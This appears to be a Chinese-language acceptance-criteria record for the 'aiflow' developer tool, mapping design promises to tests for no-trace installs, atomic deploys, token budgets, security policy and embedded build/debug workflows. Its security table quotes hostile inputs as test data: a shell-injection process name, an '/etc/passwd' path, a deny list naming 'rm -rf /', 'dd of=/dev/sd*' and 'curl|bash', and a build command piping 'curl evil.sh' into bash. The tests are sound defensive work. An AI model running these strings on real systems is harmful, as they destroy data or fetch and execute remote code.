> 📋 层级：L3 记录｜状态：🚧 初稿｜必读：按任务查｜修改权限：只追加，不修改历史
> **用途**：把 `docs/WHAT_IT_IS.md`（终局验收）/ `ARCHITECTURE.md` 的承诺，转化为可执行的测试断言。
> **原则**：没有测试的承诺等于没有承诺。每条断言必须能"违约时失败"。
> **编号约定**：每条断言末尾标注对应的 `ARCHITECTURE.md` P 编号，便于修复时定位。

# 验收标准

---

## 1. 无痕验收（对应 G8 / 红线 1）

| # | 断言 | 对应 P 编号 | 对应测试文件 | 状态 |
|---|---|---|---|---|
| T-1.1 | `aiflow init .` 后，`git status --porcelain` 为空 | P0-6 | `tests/contract/test_no_trace_init.py` | ✅ |
| T-1.2 | `aiflow doctor` 后，`~/.config/pip/pip.conf` 的 mtime 未变 | P0-6 | `tests/contract/test_no_trace_doctor.py` | ✅ |
| T-1.3 | `aiflow clean --purge --global-cache --yes` 后，`~/.claude.json` 中无 aiflow 注册，`data/` 已删除 | P0-6 | `tests/contract/test_clean_purge.py` | ✅ |
| T-1.4 | 默认 `--db` 路径在 `data/workspaces/<hash>/` 下，不在 CWD | P0-6 | `tests/unit/test_default_db_path.py` | ✅ |
| T-1.5 | `init` 不修改 `.gitignore`（即使项目是 git 仓库） | P0-6 | （合并入 T-1.1） | ✅ |
| T-1.6 | `init` 生成的 `profile.md` 不含 `.aiflow/` 指引；profile.yaml 落在工具侧 | W5-3 | `tests/contract/test_no_trace_init_guidance.py` | ✅ |

---

## 2. 副作用幂等与调度可靠性验收（对应 G3 / 红线 3）

| # | 断言 | 对应 P 编号 | 对应测试文件 | 状态 |
|---|---|---|---|---|
| T-2.1 | 模拟 `apply_patch` 在 `git apply` 中途失败，工作区文件内容与 patch 前一致 | P0-3 | `tests/unit/test_apply_patch_rollback.py` | ✅ |
| T-2.2 | 多文件 patch 第 2 个文件失败，第 1 个文件不被写入 | P0-4 | `tests/unit/test_text_patch_atomic.py` | ✅ |
| T-2.3 | 模拟 `deploy_ssh` 在 scp 中途失败，目标板上的旧二进制仍可执行 | P0-5 | `tests/unit/test_deploy_ssh_atomic.py` | ✅ |
| T-2.4 | build 失败 2 次后 verify 失败，verify 仍能触发 2 次重试（计数隔离） | P0-7 | `tests/unit/test_retry_isolation.py` | ✅ |
| T-2.5 | 工作流运行超过锁租约时长，锁被心跳续租，其他任务无法抢占 | P1-2 | `tests/unit/test_lock_heartbeat.py` | ✅ |
| T-2.6 | 节点执行超时（`fn(merged)` 用 `join(timeout)` 包装）后，任务标 `failed` + `timeout` 错误，不永久 `running` | P1-3 | `tests/unit/test_node_timeout.py` | ✅ |
| T-2.7 | JLink 脚本超时后清理整个进程组：POSIX 下 `Popen(start_new_session=True)` + `os.killpg(SIGKILL)`；killpg 失败回退 `p.kill()`；正常结束不误杀 | P2-20 | `tests/unit/test_jlink_process_group.py`（4 条） | ✅ |
| T-2.8 | `serial_read` 的 `timeout_sec` 是主线程等待上限：底层 read 阻塞时仍在期限内返回；数据经 reader thread + queue 汇总；`max_bytes` 是精确上限 | P2-19 | `tests/unit/test_serial_reader_thread.py`（4 条） | ✅ |

---

## 3. token 预算验收（对应 G5 / 红线 2）

| # | 断言 | 对应 P 编号 | 对应测试文件 | 状态 |
|---|---|---|---|---|
| T-3.1 | 完整链路（含 `classify_symptom` + `analyze_crash` + `propose_fix` + `generate_jlink_script` + `collect_physical`）跑完后，`tasks.token_used` 等于各节点 LLM 调用 `tokens_used` 之和 | P1-1 | `tests/unit/test_token_budget_wiring.py`（节点级累加已覆盖；完整链路集成可加强） | ✅ |
| T-3.2 | `profile.token_budget=1000` 时，链路超预算触发 `g-token-budget` gate | P1-1 | 待新增 `tests/unit/test_token_budget_gate.py`（P1-1 数据已接线，gate 集成触发测试待补） | ⬜ |
| T-3.3 | 纯规则节点（不调 LLM）返回 `token_used_delta=0`，不污染累加 | P1-1 | `tests/unit/test_token_budget_zero.py` | ✅ |

---

## 4. 安全验收（对应 G8 / 红线 1 / 红线 2）

| # | 断言 | 对应 P 编号 | 对应测试文件 | 状态 |
|---|---|---|---|---|
| T-4.1 | `gdb_attach(process_name="myapp; touch /tmp/pwned")` 后 `/tmp/pwned` 不存在 | P0-1 | `tests/unit/test_gdb_attach_injection.py` | ✅ |
| T-4.2 | `scp_put(remote_dst="/opt/app_backup/x")` 在 `target_dir="/opt/app"` 时返回 `workspace_denied` | P0-2 | `tests/unit/test_scp_put_prefix_bypass.py` | ✅ |
| T-4.3 | `ssh_run` 在 `policy.action == "ask"` 时返回 `policy_denied`，不执行命令 | P0-10 | `tests/unit/test_ssh_run_ask_blocked.py` | ✅ |
| T-4.4 | `git push --force` 永远 deny | — | `tests/unit/test_policy_deny.py`（已有） | ✅ |
| T-4.5 | `rm -rf /` / `dd of=/dev/sd*` / `curl|bash` 永远 deny | — | `tests/unit/test_policy_deny.py`（已有） | ✅ |
| T-4.6 | `scp_put(local_src="/etc/passwd")` 在 `profile.root="/home/user/project"` 时返回 `workspace_denied`（源路径越界拦截） | P0-9 | `tests/unit/test_scp_put_source_path.py` | ✅ |
| T-4.7 | `deploy_ssh` 的 `target_dir` 含 `;` 时，远程 shell 不执行注入部分（`shlex.quote` 生效） | P0-11 | `tests/unit/test_deploy_ssh_target_dir_injection.py` | ✅ |
| T-4.8 | `CMakeAdapter(command="cmake --build build && curl evil.sh | bash")` 被 policy deny（或 `shell=True` 被移除，`&&` 不被执行） | P1-15 | `tests/unit/test_build_command_injection.py`（7 条：4 元字符拒绝 + argv 列表 + 引号失败 + steps 保护） | ✅ |
| T-4.9 | `policy.default_project_policy_path(project_root)` 返回路径不在 `project_root` 下；`aiflow policy set --scope project` 后 `project_root` 下无 `.aiflow/` | P0-12 | `tests/unit/test_policy_project_path_no_trace.py` | ✅ |

---

## 5. 契约验收（对应红线 2）

| # | 断言 | 对应 P 编号 | 对应测试文件 | 状态 |
|---|---|---|---|---|
| T-5.1 | `submit_gate` 收到 `{"value": "foobar"}` 时返回 `make_failure`，状态不变 | P1-8 | `tests/unit/test_submit_gate_validation.py`（5 条） | ✅ |
| T-5.2 | `start_workflow` 在 `profile.type` 不匹配 `workflow.requires.project_type` 时返回 `env` 错误，不创建任务 | P1-10 | `tests/unit/test_workflow_requires.py`（3 条） | ✅ |
| T-5.3 | `vision.analyze_image` 在 `image_kind="oscilloscope"` 且 `question` 含"频率"时，`evidence_quality` 不为 `conclusive` | P1-17 | `tests/unit/test_vision_quality_enforcement.py`（4 条） | ✅ |
| T-5.4 | `debug_jlink` 在 `returncode != 0` 时返回 `make_failure`，不返回 `ok=True` | P1-13 | `tests/unit/test_jlink_returncode.py`（4 条） | ✅ |
| T-5.5 | `start_workflow` 的 MCP 签名与 `CLAUDE.md` 的示例逐字一致 | — | 待新增 `tests/contract/test_start_workflow_signature.py` | ⬜ |
| T-5.6 | `KeilAdapter` 在"源码无变更、`axf` mtime 未更新、日志残留上次的 `0 Error(s)`"时，不误判为成功（构建前删旧日志） | P1-16 | `tests/unit/test_keil_success_detection.py`（4 条：2 旧日志误判 + 2 保护性） | ✅ |
| T-5.7 | `user_execute_script` 自动执行失败并降级到人工 gate 时，`state_dict["warnings"]` 包含失败原因（不静默降级） | P1-19 | `tests/unit/test_user_execute_script_warnings.py`（3 条） | ✅ |
| T-5.8 | `mcu_debug_crash.yaml` 的 `collect_physical` 索引 > `verify` 索引（`physical_nodes.py` 依赖 `state_dict["verify"]` 判断是否触发 gate，必须在 verify 之后） | P0-8 | `tests/unit/test_mcu_workflow_order.py` | ✅ |
| T-5.9 | `collect_physical` 和 `user_execute_script` 的 `gate_type` 为 `gap_answer`；`gap_answer` 下 `{"value": "skip", "gap_id": "..."}` 合法（P1-8 引入的 skip 回归 bug 由本方案修复） | P1-9 | `tests/unit/test_gate_type_semantic.py`（6 条） | ✅ |
| T-5.10 | 工具失败时 `next_actions` 携带可恢复建议：`make_failure` 接受 `next_actions` 参数；`build` 6 处失败点 / `build_keil` 9 处失败点 / `start_workflow` 对不存在 workflow 列出可用 workflow | P1-14 | `tests/unit/test_failure_recoverable_hints.py`（9 条） | ✅ |
| T-5.11 | 脱敏内置密钥规则不能被 alias/custom 绕过：alias 拆分密钥后无残余片段；alias/custom 拼出的密钥形状被二次扫描脱敏；非密钥 alias 行为不变 | P2-12 | `tests/unit/test_redact_alias_secret_order.py`（5 条） | ✅ |
| T-5.12 | LLM API key 只来自 `DEEPSEEK_API_KEY`：不读 `~/.claude/settings.json` / `~/.claude.json`；无 key 时 `_get_client` 抛 `LLMNotConfigured` | P2-6 | `tests/unit/test_llm_api_key_source.py`（7 条） | ✅ |
| T-5.13 | `resolve_profile_path` 用 `WORKSPACES_DIR/index.json` 做 O(1) 查找：首次解析建立索引、命中时不再线性扫描；索引缺失/过期时回退扫描并原子重建；项目目录零写入 | P2-17 | `tests/unit/test_profile_index.py`（4 条） | ✅ |
| T-5.14 | RAG 代码索引用 `merge_insert` 增量更新：未变化文件不重新向量化、不 drop 已有表；变更文件按 `id` upsert 且不产生重复行；已删除文件的行被清理；manifest 原子更新 | P2-9 | `tests/unit/test_rag_index_incremental.py`（4 条） | ✅ |
| T-5.15 | 死代码已移除且不得回流：`aiflow/core/locks.py` 与 `aiflow/graphs/git_merge.py` 不存在、不可 import；包内无 Python 源文件重新引用它们 | P2-1 | `tests/contract/test_dead_code_removed.py`（3 条） | ✅ |
| T-5.16 | `DeployAdapter.artifact` 语义统一：支持覆盖的 adapter 声明 `artifact_supported=True`；Keil/PlatformIO 声明 `False` 并对显式 artifact 返回明确失败（不静默忽略）；MCP `deploy` 暴露并透传 `artifact` | P2-4 | `tests/unit/test_deploy_artifact_contract.py`（4 条） | ✅ |
| T-5.17 | `build_qmake` 根目录多个 `.pro` 且未配置 `build.pro_file` 时返回失败（错误列出文件名、`next_actions` 指向 `build.pro_file`），不执行 qmake/make；显式配置后正常构建 | P2-18 | `tests/unit/test_build_qmake.py`（2 条） | ✅ |
| T-5.18 | MCU 断点脚本生成使用 `retrieved["results"]` 拼接代码上下文；`analyze_crash_logs(evidence=...)` 独立脱敏并写入 `<untrusted_data source="hardware_evidence">` 块，不混入 symptom；`analyze_crash` 节点按此传参 | P2-10 | `tests/unit/test_mcu_nodes.py`（1 条）、`tests/unit/test_llm.py`（1 条）、`tests/unit/test_debug_crash_evidence.py`（1 条） | ✅ |
| T-5.19 | MCP 工具面恰好 10 个、低层工具不再平铺暴露（namespace 分组目标由「10 工具」契约达成）；`AIFLOW_MCP_NAMESPACE` 只改 server 名前缀、不改工具名 | P2-5 | `tests/contract/test_mcp_surface.py`（5 条）、`tests/unit/test_mcp_namespace.py`（5 条） | ✅ |
| T-5.20 | `git_merge` 有真实 workflow 文件且选链可命中：`select_workflow(any, "git_merge") == "git_merge"`；runner 能跑通无冲突与双 gate 两条路径 | P2-14 | `tests/unit/test_workflow_engine.py`（select 参数化）、`tests/unit/test_runner.py`（2 条） | ✅ |
| T-5.21 | `mcu-generic` 不作为虚假类型广告：`mcu_debug_crash` 的 selection/requires 均不含它，`select_workflow("mcu-generic", "debug_crash")` 返回 `None` | P2-15 | `tests/contract/test_project_type_mapping.py`（1 条） | ✅ |
| T-5.22 | `conflict_strategy` gate 不再接受 `ai_suggest`；strategy gate 只提供 ours/theirs/manual 三个可执行选项；`apply_strategy` 仅对 manual 走人工路径 | P2-13 | `tests/unit/test_gate.py`（参数化）、`tests/unit/test_git_merge_nodes.py`（1 条） | ✅ |
| T-5.23 | 摘要渲染器由 workflow YAML 的 `summary` 字段选择：已知 workflow 必须声明；任意 workflow 名只要声明即可使用对应渲染器；未知键回退 generic | P2-2 | `tests/unit/test_summary_externalized.py`（3 条） | ✅ |
| T-5.24 | `scan_hints` 覆盖 init 启发式：write_dirs/readonly_dirs 替换默认分类；project_type 强制类型并记 gap；skip_dirs 阻止递归构建标记探测；`init --force` 复用已有 profile 的 hints 并写回 | P2-3 | `tests/unit/test_init_scan_hints.py`（5 条） | ✅ |
| T-5.25 | `install.sh` 默认只装 `core,dev`（不含 rag），`--with-rag` 显式启用；脚本 `bash -n` 语法通过（无 bash 环境自动 skip） | P2-7 | `tests/contract/test_install_defaults.py`（2 条） | ✅ |
| T-5.26 | `doctor` 的 `env_*` 用 `info` 状态；`ok` 只受 `warn`/`fail` 影响，`info` 不计入；渲染用 `[i]` 符号且环境正常时汇总为 `OK` | P2-8 | `tests/unit/test_doctor_info_status.py`（5 条） | ✅ |
| T-5.27 | `collect_evidence` 串口自动救场时，`service_logs.txt` 只含硬件日志（无"自动救场"标记）；救场事实写入 `collect.serial_fallback`（configured_port/active_port/reason）；未发生切换时为 `None` | P2-11 | `tests/unit/test_collect_serial_fallback.py`（2 条） | ✅ |
| T-5.28 | `install.sh` 不 export `PIP_INDEX_URL`；未设置时把华为云镜像经 `pip install -i` 传参并打印提示；用户已设置时沿用用户源；脚本 `bash -n` 通过（无 bash 环境自动 skip） | P2-16 | `tests/contract/test_install_pip_index.py`（2 条） | ✅ |
| T-5.32 | verify 串口救场时 `verify_logs.txt` 只含硬件日志；救场事实写入 `verify.serial_fallback`；service 标记 auto-detected | 小缺陷 S1 | `tests/unit/test_verify_serial_fallback.py`（1 条） | ✅ |
| T-5.33 | `install.ps1` 不覆盖 `$env:PIP_INDEX_URL`/`$env:PIP_TRUSTED_HOST`；默认 `core,dev`，`-WithRag` 显式启用；镜像/用户源经 `pip install -i/--trusted-host` 并提示 | 小缺陷 S2 | `tests/contract/test_install_ps1.py`（3 条） | ✅ |
| T-5.34 | `sniff_serial_ports` 的每次 read timeout 不超过剩余预算（短 timeout 不被 0.1s 阻塞拖长）；仍能返回 active_port/text | 小缺陷 S3 | `tests/unit/test_sniff_serial_timeout.py`（2 条） | ✅ |
| T-5.35 | `params.local_log_path` 存在时，`analyze_crash` 不调用 `select_evidence`，不 attach gdb / 不拉 journalctl；仅分析给定日志并记 warning | 小缺陷 S4 | `tests/unit/test_analyze_local_replay.py`（1 条） | ✅ |
| T-5.36 | gdb/gdbserver 的进程名解析先 `systemctl MainPID`，fallback `pgrep` 排除 `$$`/`$PPID`；数字 PID 直用；注入测试仍通过（不抓到 bash 包装进程） | 小缺陷 G1 | `tests/unit/test_debug_gdb.py`、`test_debug_gdbserver.py`、`test_gdb_attach_injection.py`（16 条） | ✅ 板端 2026-11-20：`debug --process main_application` → PID **102028**（MainPID），栈 `winMain/app_init/main`，gdbserver detach；不再抓 bash |
| T-5.37 | MCP server 启动时记录 `.py` 代码指纹；工具返回时指纹变化则加 stale warning + restart next_action；运行状态文件记录 pid/fingerprint；`serve --check` 报告运行中 server 的 stale 状态；指纹能检测文件变化 | 小缺陷 G2 | `tests/contract/test_mcp_stale_detection.py`（7 条） | ✅ |
| T-5.38 | 进程探活统一走 `aiflow.core.process.pid_alive`；Windows 用 `OpenProcess + GetExitCodeProcess`，不调用 `os.kill(pid, 0)`；daemon/mcp_server 共用 | 小缺陷 G3 | `tests/unit/test_daemon.py`、`tests/contract/test_mcp_stale_detection.py`（20 条相关） | ✅ |
| T-5.39 | Windows 测试可移植性：POSIX-only 测试 skipif；路径用 tmp_path/Path，不硬编码 `/tmp`/分隔符；平台相关断言分支；Windows 全量不应出现 Linux 绿、Windows 红 | 小缺陷 G4 | `tests/unit/test_jlink_process_group.py`、`tests/unit/test_profile_company.py` | ✅ |
| T-5.40 | 测试脚手架 `subprocess.run(..., text=True)` 显式 `encoding="utf-8"`；`install.sh` 的 UTF-8 中文输出在 Windows GBK 默认下可断言（不出现 `UnicodeDecodeError` / `stdout=None`） | 小缺陷 G5 | `tests/contract/test_install_pip_index.py`（2 条） | ✅ Windows 全量 1147 passed + 3 skipped（2026-11-20） |
| T-5.41 | 生产代码子进程解码统一：`core.proc.run_capture` 字节捕获 + `decode_output` UTF-8 → GBK → Latin-1 严格回退；`None`/`str` 兼容；`input=<str>` 编码 UTF-8；19 个文件 35 处不再依赖平台默认编码 | 小缺陷 G6 | `tests/contract/test_proc_decode.py`（8 条） | ✅ Windows 全量 1155 passed + 3 skipped（2026-11-20）；真实 GBK 字节回退冒烟通过 |
| T-5.42 | 显式 `build.adapter: ""` 保留为“无构建闭环”（W4-2），不被默认成 cmake；未写键/null 的旧 v1 仍默认 cmake；v1 空 adapter 不判校验错误；`doctor.ready` 不提供 build；`aiflow build` 明确报 “no build adapter configured” 且不派发 cmake | 小缺陷 G7 | `tests/contract/test_profile_empty_adapter.py`（7 条） | ✅ Windows 全量 1162 passed + 3 skipped（2026-11-21）；真实 profile `upper_pc_sim3` 复验：doctor 不再列 build，build 报 adapter 缺失 |
| T-5.43 | 没有 `deploy` 段（或 `deploy: {}`）表示“无部署闭环”，不默认 ssh；`doctor.ready` 不提供 deploy；`aiflow deploy` 明确报 “no deploy adapter configured”；写了 deploy 段但省略 adapter 键的旧 profile 仍默认 ssh | 小缺陷 G8 | `tests/contract/test_profile_no_deploy.py`（5 条） | ✅ Windows 全量 1167 passed + 3 skipped（2026-11-21）；D86 profile 复验：doctor 不再列 deploy，deploy 报 adapter 缺失 |
| T-5.44 | C3 Windows 验收脚本 PS 5.1 兼容：版本探测避开内嵌双引号；`-FromDir` 显式传 `-PythonVersion`；空 `--pip-version` 不传给原生 exe；`-Extras` 数组/逗号字符串归一；bash sidecar 去掉 Git Bash binary-mode `*`；C3 测试按宿主平台分支 | C3 Windows 收尾 | `tests/contract/test_windows_acceptance.py`（4 条）、`test_bundle_*`、`test_install_offline`、`test_setup_uninstall_mcp`、`test_profile_resolve_cwd` | ✅ Windows 1254 passed + 16 skipped（2026-11-24）；`accept_windows.ps1` RESULT: PASS @ e6c8657 |

---

## 6. 认知层验收（对应 G2）

| # | 断言 | 对应 P 编号 | 对应测试文件 | 状态 |
|---|---|---|---|---|
| T-6.1 | `classify_symptom` 在 LLM 返回非法标签时，`tags` 被过滤为合法子集，且 `warnings` 记录被过滤的标签 | P1-4 | `tests/unit/test_classify_symptom_schema.py` | ✅ |
| T-6.2 | `classify_symptom` 在首次 JSON 解析失败时，附解析错误重试一次（validate-repair-retry） | P1-4 | `tests/unit/test_classify_symptom_schema.py`（合并入 T-6.1） | ✅ |
| T-6.3 | `retrieve_context` 在 RAG 不可用（import 失败 / search_code 异常或 ok=False / 空结果）时，`warnings` 分别含 `rag_unavailable` / `rag_failed` / `rag_empty`，而不是空成功 | P1-12 | `tests/unit/test_retrieve_rag_fallback_warning.py` | ✅ |
| T-6.4 | `classify_symptom` 评估集（126 条：口语变体/多标签/负面）标签准确率 ≥ 阈值；真实 LLM 实测 exact 0.873、负面 0.958（2026-11-20，`AIFLOW_ENABLE_LLM=1` + `AIFLOW_RUN_LLM_EVAL=1`） | P1-18 | `tests/evaluation/test_symptom_classification.py`（4 条：数据契约/指标自测/离线基线/opt-in LLM） | ✅ |
| T-6.5 | `classify_symptom` 的 prompt 含多标签/unknown 显式规则（结构完整性测试，4 条） | P1-5 | `tests/unit/test_classify_prompt_rules.py` | ✅ |
| T-6.6 | RAG 代码分块按函数边界：C/C++ 大括号函数/多行签名不跨 50 行切断；注释/字符串大括号不误判；`namespace`/`extern "C"` 包装层保留函数边界；Python 顶层 def/class + 装饰器跟随；无边界文件回退 50 行窗口 | P1-6 | `tests/unit/test_rag_indexer_chunking.py`（12 条） | ✅ |
| T-6.7 | `get_model()` 进程内只加载一次；加载失败不缓存、下次重试；`embed_texts()` 复用模型但每次 encode；并发只加载一次 | P1-7 | `tests/unit/test_embedder_cache.py`（4 条） | ✅ |

---

## 7. 已有测试与待新增测试的映射

| 类别 | 已有测试 | 待新增测试 | 缺口 |
|---|---|---|---|
| 无痕 | `test_no_trace_init.py`、`test_no_trace_doctor.py`、`test_clean_purge.py`、`test_default_db_path.py`、`test_no_trace_init_guidance.py`（T-1.6，W5-3） | 无 | 0 条 |
| 副作用幂等 | `test_retry_restore.py`（部分）、`test_apply_patch_rollback.py`（T-2.1）、`test_text_patch_atomic.py`（T-2.2）、`test_deploy_ssh_atomic.py`（T-2.3）、`test_retry_isolation.py`（T-2.4）、`test_lock_heartbeat.py`（T-2.5）、`test_node_timeout.py`（T-2.6）、`test_jlink_process_group.py`（T-2.7，P2-20）、`test_serial_reader_thread.py`（T-2.8，P2-19） | 无 | 0 条 |
| token 预算 | `test_token_budget_resolve.py`（仅预算解析）、`test_token_budget_wiring.py`（T-3.1）、`test_token_budget_zero.py`（T-3.3） | T-3.2 | 1 条 |
| 安全 | `test_policy_deny.py`、`test_workspace_deny.py`、`test_gdb_attach_injection.py`、`test_scp_put_prefix_bypass.py`、`test_ssh_run_ask_blocked.py`、`test_scp_put_source_path.py`、`test_deploy_ssh_target_dir_injection.py`、`test_policy_project_path_no_trace.py`、`test_build_command_injection.py`、`test_redact_alias_secret_order.py`（T-5.11，P2-12）、`test_llm_api_key_source.py`（T-5.12，P2-6） | 无 | 0 条 |
| 契约 | `test_gate.py`（仅 schema 定义）、`test_mcu_workflow_order.py`（T-5.8）、`test_submit_gate_validation.py`（T-5.1）、`test_gate_type_semantic.py`（T-5.9）、`test_workflow_requires.py`（T-5.2）、`test_jlink_returncode.py`（T-5.4）、`test_vision_quality_enforcement.py`（T-5.3）、`test_keil_success_detection.py`（T-5.6）、`test_failure_recoverable_hints.py`（T-5.10）、`test_user_execute_script_warnings.py`（T-5.7，W5-3）、`test_profile_index.py`（T-5.13，P2-17）、`test_rag_index_incremental.py`（T-5.14，P2-9）、`test_dead_code_removed.py`（T-5.15，P2-1）、`test_deploy_artifact_contract.py`（T-5.16，P2-4）、`test_build_qmake.py`（T-5.17，P2-18）、`test_mcu_nodes.py`/`test_llm.py`/`test_debug_crash_evidence.py`（T-5.18，P2-10）、`test_mcp_surface.py`/`test_mcp_namespace.py`（T-5.19，P2-5）、`test_workflow_engine.py`/`test_runner.py`（T-5.20，P2-14）、`test_project_type_mapping.py`（T-5.21，P2-15）、`test_gate.py`/`test_git_merge_nodes.py`（T-5.22，P2-13）、`test_summary_externalized.py`（T-5.23，P2-2）、`test_init_scan_hints.py`（T-5.24，P2-3）、`test_install_defaults.py`（T-5.25，P2-7）、`test_doctor_info_status.py`（T-5.26，P2-8）、`test_collect_serial_fallback.py`（T-5.27，P2-11）、`test_install_pip_index.py`（T-5.28，P2-16）、`test_proc_decode.py`（T-5.41，G6）、`test_profile_empty_adapter.py`（T-5.42，G7）、`test_profile_no_deploy.py`（T-5.43，G8） | T-5.5 | 1 条 |
| 认知层 | `test_llm.py`、`test_retrieve.py`、`test_classify_prompt_rules.py`（T-6.5）、`test_classify_symptom_schema.py`（T-6.1/T-6.2）、`test_retrieve_rag_fallback_warning.py`（T-6.3）、`test_rag_indexer_chunking.py`（T-6.6，P1-6）、`test_embedder_cache.py`（T-6.7，P1-7）、`test_symptom_classification.py`（T-6.4，P1-18） | 无 | 0 条 |

**总计 58 条测试断言：56 条已实现，2 条待新增。**

---

## 8. 更新纪律

### 8.1 测试分层（2026-11-25）

- **默认全量**：`pytest -q`（含 `slow`；真实 LLM 评估仍 opt-in skip），约 33s，1294 passed + 2 skipped。
- **快速回路**：`pytest -q -m "not slow"`，跳过 7 条 slow，约 27s，1287 passed + 2 skipped。
- **契约回路**：`pytest -q tests/contract tests/evaluation`，约 11s（3 条离线评估；真实 LLM 仍 skip）。
- **真实 LLM 评估**：`AIFLOW_ENABLE_LLM=1 AIFLOW_RUN_LLM_EVAL=1 pytest -q tests/evaluation`——会消耗 API，只在明确要评估时开。
- markers `slow` / `llm` 定义在 `pyproject.toml`；**默认全量不排除 slow**，提交前仍跑全量。
- **默认测试不调用 aiflow API**：去掉/替换 key、甚至设 `AIFLOW_ENABLE_LLM=1` 时，未 mock 的真实客户端也会被 conftest 护栏拦截；只有 `AIFLOW_ENABLE_LLM=1` + `AIFLOW_RUN_LLM_EVAL=1` 的 `llm` 评估测试会真实调用。


- **每条断言必须能"违约时失败"**。不能写成"验证一下大概没问题"。
- **每条断言必须标注对应测试文件**。没有测试文件的断言，视为未实现。
- **每条断言必须标注对应 P 编号**。没有 P 编号的断言，说明它对应的修复项不在批次表中，需要补进 `ARCHITECTURE.md` §8。
- **新增承诺时，必须同步新增断言**。先写断言，再写实现（TDD 的契约版）。
- **批次完成时，更新本文件的"状态"列**：⬜ 未实现 → 🚧 实现中 → ✅ 已实现。

---

## 9. 新路线验收（W0-W5）

> 对应 `docs/ROUTE.md`。外部硬件相关验收用 mock/录制输出；真实硬件验收由指挥官在实验室完成，CI 不依赖硬件。

### W0：文档 + 清理 + 真实 profile

| # | 断言 | 验收 |
|---|---|---|
| W-0.1 | `docs/PLAYBOOK_NEW_COMPANY.md` / `ROUTE.md` / `PROFILES.md` / `WORKFLOWS.md` / `EVIDENCE_AND_RAG.md` 存在且被 README/CLAUDE 引用 | ✅ |
| W-0.2 | D8013 / D500 / HC32 三份 profile 存在，`doctor` 能解析并列出 missing/unknown | 🟡 D8013 ✅（Linux）、HC32 ✅（Windows `wirelessLed_c00b24ab`）；D500 pending（无设备） |
| W-0.3 | `profiles/.aiflow/`、`profiles/test-upload.txt` 不再存在；`measurement.py` 无 db 时不写 CWD `.aiflow/` | ✅ `tests/unit/test_measurement.py`、`tests/contract/test_no_trace_measurement.py` |
| W-0.4 | `E:\aiflow\test\wirelessLed\.mcp.json` / `CLAUDE.md` 已清理（需批准） | ✅ 已移至工具侧 `wirelessLed_c00b24ab/cleanup_backup_20261119/`（未删除，可恢复） |

### W1：D8013 Qt/Linux

| # | 断言 | 验收 |
|---|---|---|
| W-1.1 | `build --host` 使用 Qt5.14.2 qmake + `-spec linux-g++` + `DEFINES+=X86` | ✅ `tests/unit/test_build_qmake.py`；真实产物 x86-64 |
| W-1.2 | `build --target` 使用 TQ3568 qmake + `-spec linux-arm-gnueabi-g++` + `DEFINES+=OLD_ARM` | ✅ `tests/unit/test_build_qmake.py`；真实产物 aarch64，sysroot 由 mkspec 注入 |
| W-1.3 | `run --host` 参数与 Qt Creator 一致 | ✅ `tests/unit/test_run.py`；真实前台/后台启动已验证 |
| W-1.4 | `deploy` 复制到 `/userdata/D8013/Firmware`、重启 `main_application`、`is-active`、抓 journal | ✅ `tests/unit/test_deploy_ssh_service.py`；真机 hash 一致、active、新 PID 12:12:46 |
| W-1.5 | `debug` 用 gdbserver + 交叉 gdb 返回 `bt`/`info threads`/`info registers` | ✅ `tests/unit/test_debug_gdbserver.py`；真机 19 线程、符号化栈、寄存器 |
| W-1.6 | `core` 支持 apport `/var/crash` 或 gdbserver 回退 | ✅ `tests/unit/test_core_dump_apport.py`；真机 apport + `.crash` + service LimitCORE=infinity |

### W2：D500 IAR/LPC

| # | 断言 | 验收 |
|---|---|---|
| W-2.1 | `build` 用 IAR 7.3 `IarBuild.exe D500.ewp -build Flash`，0 errors | ✅ IAR 7.3 真机已实测；`tests/unit/test_build_iar.py`（mock argv/0 errors） |
| W-2.2 | `doctor` 检测 IAR 版本/CMSIS；IAR 9.2 缺 `core_cmFunc.h` 时提示用 7.3 | 🟡 `test_doctor_v2.py` 已检查 exe/project/config 路径；CMSIS 版本探测留 Windows |
| W-2.3 | `flash` 用 JLink `loadfile + VerifyBin`，`Verify successful` | 🟡 `test_deploy_jlink.py`；adapter 已在 HC32 真机验证，D500 无设备暂缓 |
| W-2.6 | `serial` 可读 MCU 日志（显式 port 或 profile telemetry） | ✅ HC32 COM17/9600 真机抓到 GATEWAY 启动行 |
| W-2.4 | `debug` 能读 PC/LR/SP；可选 JLinkGDBServer + gdb | ✅ `debug_jlink` 已有 returncode/regs + 测试；完整 MCU gdb 可选 |
| W-2.5 | 不修改 `.ewp`；不写公司仓库 | ✅ adapter 只读 `.ewp`，脚本在工具侧 workspace |

### W3：HC32 Keil

| # | 断言 | 验收 |
|---|---|---|
| W-3.1 | `build --target Gateway` UV4 0 errors | ✅ 已实测 |
| W-3.2 | `flash` JLink `loadfile + VerifyBin`，`Verify successful` | ✅ Windows 真机 `verify_ok=true`（.axf 经 fromelf 转 bin） |
| W-3.3 | `deploy_keil` 有 policy 确认、烧写前删旧 flash log | ✅ `test_deploy_keil.py`（policy ask/deny + 旧 log 删除） |
| W-3.4 | 串口 reset/read 可用 | 🟡 读 ✅（COM17/9600）；`--reset` 可选后续 |

### W4：泛化

| # | 断言 | 验收 |
|---|---|---|
| W-4.1 | `init` 的每个 project_type 映射到 adapter/workflow，或明确"无闭环" | ✅ `tests/contract/test_project_type_mapping.py`（8 条） |
| W-4.2 | 新项目只改 profile 即可 brief/doctor，不改核心 | ✅ `tests/contract/test_brief_fallback.py`（profile / 无 profile / 未知类型） |
| W-4.3 | 没有 adapter 时 fallback brief + 原语可用 | ✅ `tests/contract/test_brief_fallback.py`（fallback=True + init/doctor 建议） |
| W-4.4 | D8013 / D500 / HC32 三份 v2 模板用同一 schema 表达，`validate_profile` 均无 error | ✅ `tests/contract/test_profile_v2_schema.py`（11 条） |
| W-4.5 | 结构违约（空 build / deploy.adapter 缺失 / debug.target.adapter 缺失 / capabilities 非 list）返回 error；未知 `project.type` 不判 error（允许 fallback） | ✅ `tests/contract/test_profile_v2_schema.py` |
| W-4.6 | 选链规则来自 workflow YAML 的 `selection` 段（改为数据驱动）；`mcu_debug_crash.requires` 接受 `mcu-iar` 与 v2 `build.target.*` | ✅ `tests/contract/test_project_type_mapping.py` |
| W-4.7 | 每个内置 adapter 声明 actions 且动作有对应方法；capability descriptor 可序列化；未知 action 注册即报错 | ✅ `tests/contract/test_adapter_contract.py` |
| W-4.8 | adapter 的 `validate()` 是 Profile 字段校验来源（core 无 adapter 字段表）；`doctor` 输出 `adapters` capability | ✅ `tests/contract/test_adapter_contract.py` |
| W-4.9 | `brief` 输出 verified/inferred/unknown + commands；只读（不写项目/不建 `.aiflow`）；CLI `--json` 可用 | ✅ `tests/contract/test_brief_fallback.py`（6 条） |

